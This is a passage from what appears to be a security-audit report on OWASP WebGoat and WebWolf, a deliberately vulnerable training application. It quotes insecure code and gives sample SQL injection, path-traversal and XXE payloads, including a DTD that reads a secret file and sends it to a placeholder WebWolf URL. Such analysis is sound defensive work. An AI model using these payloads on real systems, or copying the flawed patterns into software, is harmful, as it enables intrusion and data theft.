- **Explanation**: `decode()` performs no validation of the attacker-supplied `encodedValue` or of the intermediate decoded length. A crafted cookie whose Base64/hex decodes to data shorter than `SALT.length()` (or invalid Base64/hex) causes `StringIndexOutOfBoundsException`/`IllegalArgumentException`. The exception propagates instead of being handled as an expected "bad cookie" outcome, resulting in unhandled 500-style failures and unhelpful errors on the unauthenticated path. This is a robustness weakness; it is also a precondition for cleanly triggering the main issue above (attackers can probe/crash the endpoint), and exception-as-control-flow on a security-relevant decode path should be replaced with explicit validation and a typed failure.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [HIGH] SQL injection via string-concatenated query (unsanitized user input)
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89 (Improper Neutralization of Special Elements used in an SQL Command / SQL Injection)
- **Evidence**:
```
public AttackResult injectableQuery(String accountName) {
  String query = "";
  try (Connection connection = dataSource.getConnection()) {
    boolean usedUnion = this.unionQueryChecker(accountName);
    query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";

    return executeSqlInjection(connection, query, usedUnion);
  } catch (Exception e) {
```
```
@PostMapping("/SqlInjectionAdvanced/attack6a")
@ResponseBody
public AttackResult completed(@RequestParam(value = "userid_6a") String userId) {
  return injectableQuery(userId);
```
- **Explanation**: The `userid_6a` request parameter is concatenated directly into the SQL string and executed via `Statement.executeQuery` in `executeSqlInjection`. There is no parameterization, allow-listing beyond the `unionQueryChecker` regex (which is only used for feedback wording, not for safety), or escaping. Any value containing `'` can break out of the `last_name` literal and inject arbitrary SQL (e.g., `' UNION SELECT ... --`), allowing the attacker to read arbitrary columns/tables, including `user_system_data`, as the `verifySqlInjection` check confirms (it requires `dave` and `passW0rD` in output). The raw query and result-set contents are then echoed back in the response, so data exfiltration is direct. Impact: full read/tamper access to the backing database subject to the account's privileges. (Note: this file is an intentionally vulnerable WebGoat training lesson; the defect is real in the code as written and must not be reused outside the training environment.)

_No other distinct, exploitable vulnerabilities are present in this file._

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [HIGH] SQL injection via string concatenation of attacker-controlled input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
public AttackResult completed(@RequestParam String action_string) {
    return injectableQueryAvailability(action_string);
}
...
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `action_string` request parameter is concatenated directly into the SQL statement and executed via `Statement.executeQuery()`. An attacker controls the full `action` value and can break out of the `LIKE` clause (e.g., by supplying a single-quote followed by arbitrary SQL) to read/modify the `access_log` table or more — this is the exact SQL injection this lesson demonstrates. Note: WebGoat is an intentionally vulnerable training application, so this weakness is by design of the lesson; if any part of this code were deployed outside the training context, it would be a directly exploitable SQLi.

### [MEDIUM] Unescaped exception message and table output reflected as raw HTML
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:79`
- **CWE**: CWE-79
- **Evidence**:
```java
return failed(this)
    .output(
        "<span class='feedback-negative'>"
            + e.getMessage()
            + "</span><br>"
            + output.toString())
    .build();
```
- **Explanation**: `e.getMessage()` (and `output`, which contains `SqlInjectionLesson8.generateTable(results)`) is embedded into an HTML fragment with no escaping and is returned to a front end that renders the `output` payload as HTML. SQL exception messages echo the failing query text, so user-controlled content from `action_string` (including injected `<script>`/HTML) can be reflected back into the page as live markup, allowing reflected XSS or page manipulation in the lesson UI. Context note: like the SQLi above, this is part of the intentionally flawed training code, so it is not a defect of a production deployment; it would be a real reflected-XSS sink in any non-training reuse of the same pattern.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [HIGH] SQL Injection via unescaped concatenation of `accountName` into query (lesson-designed flaw)
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```
String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
```
- **Explanation**: `accountName` comes from the HTTP request (`@RequestParam String userid`, line 39) and is concatenated directly into the SQL text, while only `login_count` is parameterized (`setInt`). An attacker controls the `userid` parameter and can break out of the string context (e.g. `x OR 1=1 --` or a UNION/stacked payload depending on the driver) to manipulate the query and return/alter rows in `user_data`. Note: this file is an intentionally vulnerable WebGoat lesson ("SqlStringInjection"), so the weakness is deliberate for training — in any non-training deployment it would be a critical injection. The success path even reveals the exploitable condition (lines 79–84: more than 5 rows returned).

### [MEDIUM] Unescaped user input reflected into output string
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:82`
- **CWE**: CWE-79
- **Evidence**:
```
.output("Your query was: " + queryString.replace("?", login_count))
```
(also lines 57–61, 88–90, 97, 104, 109–114)
- **Explanation**: Both `accountName` (embedded in `queryString`) and `login_count` are concatenated into the `output` field unsanitized and returned to the caller. WebGoat renders this assignment output in the browser; input containing HTML/JS (e.g. `<script>...</script>`) would be reflected into the page, enabling script execution in the user's browser context. The `login_count` branch is additionally echoed directly before parsing. (The REST response itself is JSON, so exploitability depends on how the front end renders the output — the insecure string construction is nonetheless present in the code.)

_No other issues in this file; the rest is standard lesson-plumbing._

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

Note: this file is part of OWASP WebGoat, a deliberately vulnerable training application, so these findings are the designed weaknesses of the lesson — they are nonetheless real, exploitable issues in the code as written.

### [CRITICAL] SQL injection via string-concatenated query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:50`
- **CWE**: CWE-89
- **Evidence**:
```
      String query =
          "SELECT * FROM employees WHERE last_name = '"
              + name
              + "' AND auth_tan = '"
              + auth_tan
              + "'";
```
- **Explanation**: `name` and `auth_tan` (both `@RequestParam`) are interpolated directly into the `SELECT` without parameterization, escaping, or allow-listing. An attacker can break out of the `last_name`/`auth_tan` string literals (e.g. `' OR '1'='1`) to read additional rows (and arbitrary data reachable by the query user), which is exactly what the lesson intends to demonstrate. The concatenation is then executed with a dataSource connection via a `Statement` (line 58), with no defense-in-depth such as parameterized queries or a least-privilege DB role.

### [MEDIUM] Cross-site scripting via unescaped result-set columns in generated HTML
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:118`
- **CWE**: CWE-79
- **Evidence**:
```
            table.append("<td>" + results.getString(i) + "</td>");
```
- **Explanation**: The table produced by `generateTable()` is returned as raw HTML in the `AttackResult` output without any encoding of cell values (or column names at line 110). Any attacker-influenced or attacker-readable string stored in the table (or returned via the SQLi above, e.g. sensitive column values) is rendered as HTML/JS, enabling reflected/stored XSS in the lesson page.

### [MEDIUM] Reflected XSS via SQLException message echoed into HTML
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:89`
- **CWE**: CWE-79
- **Evidence**:
```
        } catch (SQLException e) {
          return failed(this)
              .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
              .build();
        }
```
- **Explanation**: The exception message from the database (which can contain the attacker-controlled query text / injected input) is inserted directly into the HTML output unescaped (same pattern at lines 94–96 for the outer `Exception`). An attacker crafting a payload that triggers an SQLException reflected back in the message can inject markup/script into the rendered page.

### [LOW] Fragile log query built by concatenation with quote replacement
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:137`
- **CWE**: CWE-89
- **Evidence**:
```
      String logQuery =
          "INSERT INTO access_log (time, action) VALUES ('" + time + "', '" + action + "')";
```
- **Explanation**: The log entry is built by concatenation, with the only mitigation being `action.replace('\'', '"')` (line 132). This is a hand-rolled sanitization: it neutralizes plain single-quote breakouts but relies on the DB not honoring backslash/escape sequences or other metacharacters; it is not a safe encoding and is bypassed by any platform/driver combination where backslash- or concatenation-based tricks apply, and it offers no parameterized fallback. It should use parameterized `PreparedStatement`s. (Note this path is mostly incidental to — not independent of — the primary SQLi, since the logged action already contains the attacker-controlled query.)

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

Note up front: this repository is OWASP WebGoat, a deliberately vulnerable training application. The query-building pattern below is the intentionally introduced defect that the lesson teaches ("SqlStringInjectionHint.9.x"), not an accidental flaw — so it should not be "fixed" in a way that breaks the lesson. That said, the code is genuinely exploitable as written, and I'll report it as is, per the review mandate.

### [HIGH] SQL injection via string concatenation in injectable query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50`
- **CWE**: CWE-89
- **Evidence**:
```
      String queryInjection =
          "SELECT * FROM employees WHERE last_name = '"
              + name
              + "' AND auth_tan = '"
              + auth_tan
              + "'";
```
- **Explanation**: `name` and `auth_tan` are bound directly as request parameters (`@RequestParam`, line 44) and concatenated into the SQL executed by `statement.execute(queryInjection)` (line 65). An attacker who controls either parameter can break out of the string literal and inject arbitrary SQL (e.g., to manipulate salary rows). The lesson's success criteria (John's salary raised, other employees' salaries unchanged) show the intended impact of a successful injection in this training context. In any non-training deployment this pattern is a direct, exploitable SQL injection and must be replaced with parameterized queries.

### [LOW] Exception message reflected to client
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:87`
- **CWE**: CWE-209
- **Evidence**:
```
            .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
```
- **Explanation**: The raw `SQLException` message is returned to the caller without sanitization/escaping. It can disclose database/schema details to the client and is emitted as unescaped HTML/JS context. Minor in a training app; in production this should be logged server-side and replaced with a generic error message.

Everything else in the file (transaction/rollback handling, `getMaxSalary` / `getSumSalariesOfOtherEmployees` read-only queries, DB connection scoping) is as the lesson requires and shows no separate defect. This is not a production-safe query layer and should not be reused outside WebGoat.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

Note up front: this is a deliberately vulnerable WebGoat training lesson (`src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java`); its flaws are the intended teaching material for the insecure-deserialization exercise, so they should not be read as flaws in a production system. They are still real, exploitable weaknesses as written, so they are reported below.

### [HIGH] Insecure deserialization of untrusted input via XStream (CVE-2013-7285)
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```
      XStream xstream = new XStream();
      xstream.setClassLoader(Contact.class.getClassLoader());
      xstream.alias("contact", ContactImpl.class);
      xstream.ignoreUnknownElements();
      ...
        contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: `payload` is attacker-controlled (`@RequestParam String payload`, line 25) and is handed to `xstream.fromXML()` with no class whitelist or denylist and no safe/secure mapper. XStream can instantiate arbitrary reachable classes from the application classpath, so a crafted XML payload can trigger constructor/setter side effects of attacker-chosen classes (and, via reflection, serialization of `ContactImpl`), e.g. deserialization gadgets executing code at parse time. This is the exact class of issue referenced by CVE-2013-7285. The payload "cleanup" (lines 34–40) only strips whitespace/`+`/`> ` around tags and is trivially bypassed, so it does not constrain the payload. A caller can be made to cause arbitrary code execution or at minimum full access to the deserialized object graph.

### [LOW] Internal exception details returned to the caller
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:44`
- **CWE**: CWE-209
- **Evidence**:
```
      } catch (Exception ex) {
        return failed(this).feedback("vulnerable-components.close").output(ex.getMessage()).build();
      }
```
- **Explanation**: The raw exception message (which can echo the attacker's payload and include class/stack-related detail) is placed in the response output. In a real deployment this leaks internal error details — e.g. classpath, class names, and payload content — aiding further attack development. In this lesson it is also the intended feedback mechanism, so treat it as low severity / informational.

No other exploitable issues found; the file performs no file I/O, no network requests, no auth/session handling, and no secrets.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [HIGH] Reflected XSS via unsanitized `field1` reflected into response output
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```java
cart.append("<p>We have charged credit card:" + field1 + "<br />");
```
- **Explanation**: `field1` is a raw `@RequestParam` value concatenated directly into an HTML string (`cart`) that is returned as `output(...)`. The only input checked against the XSS pattern is `field2` (line 52), which is never reflected; `field1` is only tested after the HTML is built (line 74), and the result is returned regardless. A crafted `field1` containing markup/script therefore executes in the victim's browser in the application's origin (script execution, DOM access, session/token exposure) — note this is the deliberate, intentionally vulnerable behavior of this WebGoat training lesson (the `xss-reflected-5a` exercise), not a hardened production path.

Severity note: this file is the OWASP WebGoat intentional-lesson code, so the "vulnerability" is by design; in any non-training deployment it would be a critical reflected-XSS issue. No other exploitable flaws were identified in this file (no unsafe deserialization, injection, hardcoded secrets, path traversal, or SSRF present).

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

Note on scope: this file is a WebGoat lesson, so the XXE/file-read behavior is the intended exercise, not a defect. The findings below are non-intentional weaknesses.

### [MEDIUM] Path traversal via unsanitized `user.getUsername()` in filesystem path
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:56`
- **CWE**: CWE-22
- **Evidence**:
```
 56  File targetDirectory = new File(webGoatHomeDirectory, "/XXE/" + user.getUsername());
 57  if (!targetDirectory.exists()) {
 58    targetDirectory.mkdirs();
 59  }
 60  try {
 61    Files.writeString(new File(targetDirectory, "secret.txt").toPath(), fileContents, UTF_8);
```
- **Explanation**: The username is concatenated directly into a path with no normalization or validation. If a username can contain `../` (e.g. via the registration/username flow), `..` segments will normalize out of the intended `XXE/<user>` directory (and `mkdirs()` will happily create attacker-influenced directories). An attacker with a crafted username can cause arbitrary directory creation and the write of `secret.txt` into an unintended location within the process's writable filesystem (including clobbering another user's `secret.txt`). The file contents are not attacker-controlled, which limits impact, but the arbitrary-file-write/overwrite and directory-creation behavior is real and unsanitized. The username should be validated against a strict allowlist or the path should be normalized and confirmed to remain under `webGoatHomeDirectory/XXE`.

### [LOW] Success check always passes when the file-contents entry is missing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:71`
- **CWE**: CWE-693
- **Evidence**:
```
 71  var fileContentsForUser = userToFileContents.getOrDefault(user, "");
 72
 73  // Solution is posted by the user as a separate comment
 74  if (commentStr.contains(fileContentsForUser)) {
 75    return success(this).build();
 76  }
```
```
 80  if (fileContentsForUser.contains(comment.getText())) {
```
- **Explanation**: When the map has no entry for the user, `getOrDefault(user, "")` yields an empty string, and Java's `String.contains("")` unconditionally returns `true`. Any request body then passes the challenge check (line 74) and, even after parsing, line 80's containment test degenerates in the same way. This is reachable whenever the map lookup misses (initialization/ordering gaps, identity-vs-value mismatch for the `WebGoatUser` key in the plain `HashMap`). The intended gate — proving possession of the exfiltrated secret — is silently satisfied by an empty value. The empty-string case should be treated as "not completed" (e.g. return `failed()` or require a non-empty recorded secret).

No other concrete vulnerabilities found — the XXE parser invocation for this file is the deliberate lesson mechanism and is not reported as a defect.

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [CRITICAL] XML External Entity (XXE) via uncontrolled external DTD/schema access in `parseXml`

- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:71-79`
- **CWE**: CWE-611
- **Evidence**:
```
    var xif = XMLInputFactory.newInstance();

    // TODO fix me disabled for now.
    if (securityEnabled) {
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
    }

    var xsr = xif.createXMLStreamReader(new StringReader(xml));
```
- **Explanation**: `parseXml` builds an `XMLInputFactory` and hands unparsed attacker-supplied XML (`String xml`) to a JAXB unmarshaller. External access is only blocked when the `securityEnabled` flag is `true`; otherwise the factory runs with default external-resource access, so the parser will resolve external DTD/schema references. An attacker who can submit XML through this path (the comment in the file notes this is where user-posted messages are parsed) can reference external entities/URLs, which can yield arbitrary file reads, disclosure of internal resources, and SSRF-style outbound requests depending on the underlying parser and application context. The `TODO fix me disabled for now` and the incomplete gating of external access make the insecure path the effective default. This mirrors the known XXE weakness of the training app this class belongs to; in any non-intended-vulnerable deployment, this is an exploitable unrestricted-external-entity flaw.

Note: this class is part of OWASP WebGoat, an intentionally vulnerable training application, so the flaw is by design in that context. The finding applies to any code that reuses this pattern (default external access + attacker-controlled XML) without disabling external DTD/schema resolution.

No other security findings beyond that (the `getOrDefault(user.getUsername(), ...)` mismatch at line 91 is a correctness/data-loss bug, not a security flaw, so it is not reported).

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [HIGH] XML External Entity (XXE) parsing of attacker-controlled content
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:58`
- **CWE**: CWE-611
- **Evidence**:
```java
  if (null != contentType && contentType.contains(MediaType.APPLICATION_XML_VALUE)) {
    try {
      Comment comment = comments.parseXml(commentStr, false);
      comments.addComment(comment, user, false);
```
- **Explanation**: The client fully controls both the `Content-Type` header and the request body. Any header whose value contains `application/xml` routes the attacker-supplied string into `CommentsCache.parseXml(commentStr, false)` with the unsafe-parse flag (`false`) passed at the call site, with no DTD/external-entity restrictions applied here. An attacker can therefore submit a malicious XML document (e.g., a DOCTYPE with an external entity) and have the application resolve external resources — leaking local files (`/etc/passwd`, `pagefile.sys`, etc.) or triggering outbound requests. This is the exact weakness the lesson is meant to teach; as written the endpoint is exploitable XXE.

### [MEDIUM] Internal error stack trace returned to the attacker
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:65`
- **CWE**: CWE-209
- **Evidence**:
```java
    } catch (Exception e) {
      String error = ExceptionUtils.getStackTrace(e);
      attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
    }
```
- **Explanation**: The raw stack trace of any parse exception (exception message, full stack, class names and internal file paths) is placed into the `AttackResult.output` field returned to the client over the wire. This discloses internal implementation details (parser internals, filesystem layout, library versions) that aid an attacker in crafting targeted XXE/injection payloads and mapping the application. The exception detail should not be echoed to the caller; only a generic failure message should be returned.

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [HIGH] XML External Entity (XXE) in untrusted XML parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```
  54        var comment = comments.parseXml(commentStr, false);
  55        comments.addComment(comment, user, false);
```
and the sample DTD served at lines 83–88:
```
  85  <!ENTITY % file SYSTEM "file:replace-this-by-webgoat-temp-directory/XXE/secret.txt">
  86  <!ENTITY % all "<!ENTITY send SYSTEM 'http://replace-this-by-webwolf-base-url/landing?text=%file;'>">
  87  %all;
```
- **Explanation**: The endpoint accepts arbitrary attacker-supplied XML (`consumes = ALL_VALUE`) and parses it with an `false` safe-mode flag, i.e. external entities are processed. An attacker supplies a malicious XML payload with an external/parameter entity to read arbitrary local files (e.g. `file:` URLs) and/or exfiltrate contents out-of-band via a remote entity, as demonstrated by the sample DTD template. This can disclose secrets on the host and, depending on the parser/IO setup, enable further attacks (SSRF via the remote entity, file disclosure).

### [LOW] Stack trace disclosure to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:60`
- **CWE**: CWE-209
- **Evidence**:
```
  59      } catch (Exception e) {
  60        error = ExceptionUtils.getStackTrace(e);
  61      }
  62      return failed(this).output(error).build();
```
- **Explanation**: Any exception during parsing/processing is caught and its full stack trace (class names, internal paths, library versions, line numbers) is placed into the response returned to the caller. This leaks internal application structure and dependency details that aid attackers in further exploitation.

Note: This file is part of the OWASP WebGoat deliberately-vulnerable training application (the XXE is the intended lesson behavior); the findings above reflect the code as it exists, not a production deployment.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [CRITICAL] Unvalidated multipart filename allows arbitrary file write/overwrite and deletion
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory) / CWE-434 (Unrestricted Upload of File)
- **Evidence**:
```
try (InputStream is = multipartFile.getInputStream()) {
  var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
  Files.deleteIfExists(destinationFile);
  Files.copy(is, destinationFile);
}
```
- **Explanation**: The attacker controls `multipartFile.getOriginalFilename()` and it is used directly in `Path.resolve()` with no normalization, no `..`/absolute-path rejection, and no extension/content-type check. An attacker can submit a filename such as `../../some/path/file` (traversal) or an absolute path (e.g. `/etc/cron.d/x`, which `resolve()` honors and which replaces the base directory entirely). Because the code also calls `Files.deleteIfExists(destinationFile)` on the attacker-controlled path before copying, the upload can delete and overwrite arbitrary files the application process can read/write, or write content (e.g., a servlet/webshell or a file in an overwritten account's directory) anywhere on disk. This is arbitrary file write/overwrite plus arbitrary file deletion.

### [MEDIUM] Absolute filesystem path disclosure via `/file-server-location` endpoint
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:69`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```
@RequestMapping(
    path = "/file-server-location",
    consumes = ALL_VALUE,
    produces = MediaType.TEXT_PLAIN_VALUE)
@ResponseBody
public String getFileLocation() {
  return fileLocation;
}
```
- **Explanation**: The endpoint (with no role/authentication requirement visible in the code) returns the configured absolute server filesystem location for the file server. An unauthenticated or low-privilege attacker can learn the deployment's filesystem layout (and the expected per-username subdirectory structure), which directly assists the path-traversal upload above and enumeration of the uploaded files. It also reveals internal deployment details.

Note: the `@ResponseBody` upload-success messages reflected from `uploadSuccess` are also model attributes in the view, but since the rendering template is not part of this file, they are not reported as a confirmed XSS.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

### [HIGH] Wildcard file resource handler exposes a configurable directory (arbitrary file read)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java:25`
- **CWE**: CWE-22
- **Evidence**:
```java
registry.addResourceHandler("/files/**").addResourceLocations("file:///" + fileLocation + "/");
```
- **Explanation**: Any request matching `/files/**` is served directly from the filesystem location supplied by the `webwolf.fileserver.location` property, with no allow-list, canonicalization check, or per-request authorization tied to a specific resource. Because the backing location is attacker-influenced only by configuration (not validated) and the mapping is a broad `**` wildcard, an authenticated-or-unauthenticated caller can enumerate and download files from the directory tree pointed to by `fileLocation`. If the configured base path or the resource resolution does not strictly constrain the resolved path (as `**` handlers historically do not), `..` segments in the request path can resolve outside the intended root and reach arbitrary files readable by the process. The impact is disclosure of any sensitive files under the configured directory (and, with path escape, beyond it). This handler should instead be scoped to a validated, canonicalized directory with explicit path-normalization and a restricted suffix allow-list.

### [MEDIUM] File-system directory creation with ignored failure and no validation
- **File**: `src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java:46`
- **CWE**: CWE-426
- **Evidence**:
```java
public void createDirectory() {
  File file = new File(fileLocation);
  if (!file.exists()) {
    file.mkdirs();
  }
}
```
- **Explanation**: At startup the app blindly creates (or reuses) the directory referenced by the `webwolf.fileserver.location` property without verifying it is a directory, is under an expected base path, or that `mkdirs()` succeeded. A relative or unexpected value will create directories at unintended locations, and if creation fails the resource handler at line 25 will still be registered against the same (possibly unwritable/nonexistent) path. While not itself an exploit, it weakens the containment of the file-serving endpoint and can silently leave the public file handler pointing at an unintended or unexpected filesystem location. Creation should be validated (directory check, canonicalized base path, error handling) before the resource handler is exposed.

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [HIGH] CSRF protection disabled on all requests
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352
- **Evidence**:
```java
          .csrf(csrf -> csrf.disable())
```
- **Explanation**: With CSRF explicitly disabled, any state-changing request (POST /files, /requests, form submissions, etc.) can be issued cross-site by an attacker using the victim's authenticated session/cookies. An attacker site can trigger authenticated actions from the victim's browser with no CSRF token validation.

### [HIGH] Passwords stored and compared in plaintext (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:85`
- **CWE**: CWE-261
- **Evidence**:
```java
  @Bean
  public NoOpPasswordEncoder passwordEncoder() {
    return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
  }
```
- **Explanation**: `NoOpPasswordEncoder` performs no hashing or salting; passwords are stored and compared as cleartext. Anyone who obtains the user store (or reads the code/logs) can replay credentials without reversing a hash, and credentials are effectively transmitted/stored unprotected.

### [HIGH] Unauthenticated POST endpoints (broken access control)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:44`
- **CWE**: CWE-306
- **Evidence**:
```java
                auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: Any unauthenticated user can directly invoke the state-changing `/files` and `/requests` endpoints. Because the rest of `anyRequest()` requires authentication, these endpoints are deliberately/mistakenly exposed to the public internet, letting anonymous users perform actions intended for authenticated users (e.g., file upload / request handling).

### [MEDIUM] Broad unauthenticated GET access to functional endpoints
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:37`
- **CWE**: CWE-284
- **Evidence**:
```java
                auth.requestMatchers(
                        HttpMethod.GET,
                        "/fileupload/**",
                        "/files/**",
                        "/landing/**",
                        "/PasswordReset/**")
                    .permitAll();
```
- **Explanation**: Unauthenticated users can read/access `/fileupload/**`, `/files/**`, `/landing/**` and `/PasswordReset/**` content. If these endpoints expose stored files or sensitive workflows, anonymous visitors can enumerate or consume data that should require authentication. Note the password reset flow being reachable without auth is normal for a reset page, but broad `/files/**` GET access is not.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

### [MEDIUM] Plaintext password persistence in `addUser`
- **File**: `src/main/java/org/owasp/webgoat/webwolf/user/UserService.java:30-32`
- **CWE**: CWE-256 (Cleartext Storage of Password) / CWE-522 (Insufficiently Protected Credentials)
- **Evidence**:
```
  public void addUser(final String username, final String password) {
    userRepository.save(new WebWolfUser(username, password));
  }
```
- **Explanation**: `addUser` receives a raw password and immediately persists it to the repository via `new WebWolfUser(username, password)` with no hashing, salting, or encoding anywhere in the save path. If `WebWolfUser` stores the supplied password verbatim (the default behavior of this entity, with `createUser()` simply reproducing the stored credential), credentials land in the database/store in clear text, so any attacker with read access to the repository — or who can enumerate/read records — recovers other users' passwords in the clear and can replay them for authentication. There is also no validation or throttling here, so this method can be used to mass-create accounts with attacker-chosen passwords. The fix is to hash (e.g., bcrypt/Argon2) the password before persistence and never store or pass the raw value downstream. Note the definitive severity depends on `WebWolfUser`, which is not shown; the weakness is nonetheless directly visible in this code's path from raw password to storage.

Everything else in the file (e.g., the generic `UsernameNotFoundException` message in `loadUserByUsername`, which avoids user-enumeration via distinct error messages) is fine as shown.

## src/main/resources/application-webgoat.properties

### [HIGH] Actuator `env` and `configprops` endpoints exposed over HTTP, leaking secrets and configuration

- **File**: `src/main/resources/application-webgoat.properties:82`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```
  80  management.health.db.enabled=true
  81  management.endpoint.health.show-details=always
  82  management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: Enabling the `env` and `configprops` endpoints and exposing them without any explicit access control causes the raw configuration/environment to be served over the web. These endpoints routinely report the full set of property values — including the TLS keystore password (`server.ssl.key-store-password=password` default on line 14), OAuth client secrets (`spring.security.oauth2.client.registration.github.client-secret` on line 85), database connection strings and other secrets that may be injected at deploy time — to anyone who can reach the endpoint. Any unauthenticated client can enumerate these values and recover deploy-time credentials, bypassing the intent of externalized secrets and weakening any environment-based access control.

### [MEDIUM] Full stack traces returned to clients

- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```
   1  spring.web.error.include-stacktrace=always
```
- **Explanation**: `include-stacktrace=always` forces Spring to attach the full exception backtrace to every error response. An attacker does not need to trigger anything unusual — any ordinary exception (404/500/validation failure) leaks the application's class names, internal package paths, line numbers, library versions, and occasionally embedded values (e.g., query strings or bound parameter names) embedded in the stack trace, significantly easing reconnaissance and exploit development against the application.

### [MEDIUM] Hardcoded default TLS keystore password

- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
  13  server.ssl.key-store=${WEBGOAT_KEYSTORE:classpath:goatkeystore.pkcs12}
  14  server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
  15  server.ssl.key-alias=${WEBGOAT_KEY_ALIAS:goat}
```
- **Explanation**: The `password` default for the TLS keystore is committed to source. Any deployment that fails to override `WEBGOAT_KEYSTORE_PASSWORD` (while leaving `WEBGOAT_SSLENABLED=true`) serves traffic backed by a keystore whose protection is publicly known. An attacker with read access to the classpath keystore (or knowledge of the default) can therefore open the keystore, extract the private key, and impersonate the server or decrypt/inspect protected material — with no legitimate operational distinction between a correctly configured and a defaulted deployment.

### [LOW] Default OAuth client credentials baked into source

- **File**: `src/main/resources/application-webgoat.properties:84-85`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
  84  spring.security.oauth2.client.registration.github.client-id=${WEBGOAT_OAUTH_CLIENTID:dummy}
  85  spring.security.oauth2.client.registration.github.client-secret=${WEBGOAT_OAUTH_CLIENTSECRET:dummy}
```
